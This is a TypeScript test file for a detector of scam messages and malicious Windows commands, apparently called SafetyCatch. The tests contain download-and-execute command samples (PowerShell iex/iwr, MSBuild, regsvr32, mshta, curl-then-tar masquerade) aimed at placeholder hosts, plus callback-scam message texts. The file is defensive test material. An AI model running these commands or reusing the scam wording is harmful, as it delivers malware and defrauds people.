// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.27 research additions (audit "SafetyCatch code audit 2026", 2026-12-11):
// - native digits (Arabic-Indic, Urdu, Devanagari, Bengali) fold to 0-9, and callback numbers may use dots;
// - curly quotes fold like the dashes already did (PowerShell reads both as quotes);
// - MSBuild (PHALT#BLYX fake blue screen, Securonix 2026-01), InstallUtil/RegAsm/RegSvcs, tar unpacking a file named
//   like a document (blueteam.cool 2026), regsvr32 loading a DLL from a share (CyberProof 2026);
// - mshta needs something to run, so a sentence that only names it is not the attack.
// Commands are built from harmless fragments (arm() removes the split marker); hosts are .test/.example.

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { analyzeCommand, analyzeMessage } from '../src/index.ts';
import { normalizeForMatch } from '../src/core/text.ts';
import { arm } from './helpers.ts';

const cmdIds = (text: string): string[] => analyzeCommand(text).findings.map((f) => f.ruleId);
const msgIds = (text: string): string[] => analyzeMessage(text).findings.map((f) => f.ruleId);

describe('0.1.27 native digits and dotted numbers', () => {
  test('digits of four scripts fold to ASCII, one to one', () => {
    const arabic = '\u0660\u0661\u0662\u0663\u0664\u0665\u0666\u0667\u0668\u0669';
    const urdu = '\u06f0\u06f1\u06f2\u06f3\u06f4\u06f5\u06f6\u06f7\u06f8\u06f9';
    const hindi = '\u0966\u0967\u0968\u0969\u096a\u096b\u096c\u096d\u096e\u096f';
    const bengali = '\u09e6\u09e7\u09e8\u09e9\u09ea\u09eb\u09ec\u09ed\u09ee\u09ef';
    for (const digits of [arabic, urdu, hindi, bengali]) {
      const n = normalizeForMatch(`x ${digits} y`);
      assert.equal(n.text, 'x 0123456789 y');
      assert.equal(n.map[2], 2);
      assert.equal(n.map[11], 11);
    }
  });

  test('an Arabic account scare with a number in Arabic-Indic digits is a callback scam', () => {
    const number = '\u0660\u0668\u0660\u0660\u0661\u0662\u0663\u0664\u0665\u0666\u0667';
    const text = `\u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u062d\u0633\u0627\u0628\u0643 \u0627\u0644\u0628\u0646\u0643\u064a. \u0627\u062a\u0635\u0644 \u0639\u0644\u0649 ${number} \u0641\u0648\u0631\u0627`;
    const ids = msgIds(text);
    assert.ok(ids.includes('msg.combo.threat-callback') || ids.includes('msg.combo.authority-callback'), ids.join(', '));
  });

  test('"call 888.555.0199 to cancel" after a fake charge is a callback scam', () => {
    const ids = msgIds('Your order of $499.99 for an Apple MacBook was charged today. If you did not make this purchase, call 888.555.0199 to cancel within 24 hours.');
    assert.ok(ids.includes('msg.combo.charge-callback'), ids.join(', '));
  });

  test('version numbers and prices with dots are not phone numbers', () => {
    assert.equal(msgIds('Please call me when version 2.4.1 is out, it costs 19.99 now.').includes('msg.callback-number'), false);
  });
});

describe('0.1.27 command rules', () => {
  test('a command name split across curly-quoted pieces is joined again', () => {
    const v = analyzeCommand(arm('powershell -c "& (\u2018ie\u2019+\u2018x\u2019) (i\u00a6wr https://x.example.test/a)"'));
    assert.ok(v.findings.some((f) => f.ruleId === 'cmd.obfuscation.hidden-keyword'), v.findings.map((f) => f.ruleId).join(', '));
  });

  test('curly quotes in ordinary text change nothing', () => {
    assert.deepEqual(cmdIds('Get-ChildItem \u201cC:\\Users\u201d | Sort-Object Name'), []);
  });

  test('MSBuild running a downloaded project is high', () => {
    const v = analyzeCommand(arm('$p=\"$env:TEMP\\b.proj\"; i\u00a6wr https://x.example.test/b.xml -OutFile $p; & \"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\ms\u00a6build.exe\" $p'));
    assert.ok(v.findings.some((f) => f.ruleId === 'cmd.lolbin.msbuild'));
    assert.ok(['high', 'critical'].includes(v.level), v.level);
  });

  test('a developer building a solution is quiet', () => {
    assert.equal(cmdIds('msbuild MySolution.sln /p:Configuration=Release /m').includes('cmd.lolbin.msbuild'), false);
  });

  test('regsvr32 loading a DLL from a share', () => {
    assert.ok(cmdIds(arm('regsvr32 /s \\\\files.example.test\\share\\upd\u00a6ate.dll')).includes('cmd.lolbin.regsvr32'));
    assert.equal(cmdIds('regsvr32 /s C:\\Program Files\\App\\mylib.dll').includes('cmd.lolbin.regsvr32'), false);
  });

  test('a sentence that only names mshta is not the attack', () => {
    assert.equal(cmdIds('Attackers abuse mshta to run HTML applications, see the report.').includes('cmd.lolbin.mshta'), false);
    assert.ok(cmdIds(arm('ms\u00a6hta https://x.example.test/a.hta')).includes('cmd.lolbin.mshta'));
    assert.ok(cmdIds(arm('ms\u00a6hta.exe vbscript:Execute("x")')).includes('cmd.lolbin.mshta'));
    assert.ok(cmdIds(arm('start ms\u00a6hta "%TEMP%\\a.hta"')).includes('cmd.lolbin.mshta'));
  });

  test('tar unpacking a "document" chained after a download is serious', () => {
    const v = analyzeCommand(arm('cu\u00a6rl -o %TEMP%\\invoice.pdf https://x.example.test/i && tar -xf %TEMP%\\invoice.pdf -C %TEMP% && start %TEMP%\\invoice.exe'));
    assert.ok(v.findings.some((f) => f.ruleId === 'cmd.win.tar-masquerade'));
    assert.ok(['high', 'critical'].includes(v.level), v.level);
  });
});
